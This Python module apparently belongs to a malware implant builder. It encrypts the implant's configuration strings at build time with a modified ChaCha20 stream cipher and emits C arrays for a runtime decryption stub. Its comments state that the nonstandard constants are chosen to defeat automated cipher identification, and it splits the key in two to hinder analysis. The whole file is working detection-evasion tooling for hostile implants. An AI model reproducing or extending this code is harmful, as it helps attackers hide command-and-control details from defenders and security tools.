"""
Compile-time string encryption for implant config strings.
Uses a ChaCha20-compatible stream cipher with project-specific constants
and a split key scheme. Strings are encrypted at build time and decrypted
at runtime by the generated C stub.
"""

import struct
import secrets
from typing import NamedTuple

# Initialization constants — NOT standard ChaCha20 "expand 32-byte k".
# These look like random noise to automated cipher identification.
_GS_IV = (0xA3B1BAC6, 0x56AA3350, 0xB5A022BC, 0x4CFA3ED1)


def _rotl32(v: int, n: int) -> int:
    return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF


def _qr(s: list, a: int, b: int, c: int, d: int) -> None:
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] = _rotl32(s[d] ^ s[a], 16)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] = _rotl32(s[b] ^ s[c], 12)
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] = _rotl32(s[d] ^ s[a],  8)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] = _rotl32(s[b] ^ s[c],  7)


def _gs_block(key: bytes, counter: int, nonce: bytes) -> bytes:
    """64-byte keystream block."""
    k = struct.unpack('<8I', key)
    n = struct.unpack('<3I', nonce)
    state = list(_GS_IV) + list(k) + [counter & 0xFFFFFFFF] + list(n)
    x = list(state)
    for _ in range(10):
        _qr(x, 0, 4,  8, 12); _qr(x, 1, 5,  9, 13)
        _qr(x, 2, 6, 10, 14); _qr(x, 3, 7, 11, 15)
        _qr(x, 0, 5, 10, 15); _qr(x, 1, 6, 11, 12)
        _qr(x, 2, 7,  8, 13); _qr(x, 3, 4,  9, 14)
    out = [(x[i] + state[i]) & 0xFFFFFFFF for i in range(16)]
    return struct.pack('<16I', *out)


def gs_encrypt(plaintext: str, key: bytes, nonce: bytes) -> bytes:
    """Encrypt plaintext (adds null terminator) and return ciphertext bytes."""
    data = plaintext.encode('utf-8') + b'\x00'
    result = bytearray()
    for blk in range(0, len(data), 64):
        ks = _gs_block(key, blk // 64, nonce)
        chunk = data[blk:blk + 64]
        result.extend(a ^ b for a, b in zip(chunk, ks))
    return bytes(result)


class StrCryptContext(NamedTuple):
    """Everything the templates need to embed and decrypt strings."""
    # key stored as two 16-byte halves (reassembled in C at runtime)
    key_a: bytes   # bytes 0..15
    key_b: bytes   # bytes 16..31
    # per-string encrypted blobs and nonces
    enc: dict      # name -> bytes
    nonce: dict    # name -> bytes (12 bytes each)

    def c_array(self, data: bytes) -> str:
        return '{' + ','.join(f'0x{b:02x}' for b in data) + '}'

    def key_a_c(self) -> str:
        words = struct.unpack('<4I', self.key_a)
        return '{' + ','.join(f'0x{w:08x}u' for w in words) + '}'

    def key_b_c(self) -> str:
        words = struct.unpack('<4I', self.key_b)
        return '{' + ','.join(f'0x{w:08x}u' for w in words) + '}'

    def enc_c(self, name: str) -> str:
        return self.c_array(self.enc[name])

    def nonce_c(self, name: str) -> str:
        return self.c_array(self.nonce[name])

    def enc_len(self, name: str) -> int:
        return len(self.enc.get(name, b''))


def make_str_crypt_context(strings: dict) -> StrCryptContext:
    """
    Build a StrCryptContext for the given dict of {name: plaintext}.
    Generates a fresh random key and per-string nonces each call.
    """
    key = secrets.token_bytes(32)
    key_a, key_b = key[:16], key[16:]
    enc = {}
    nonce = {}
    for name, plaintext in strings.items():
        n = secrets.token_bytes(12)
        nonce[name] = n
        enc[name] = gs_encrypt(plaintext, key, n)
    return StrCryptContext(key_a=key_a, key_b=key_b, enc=enc, nonce=nonce)
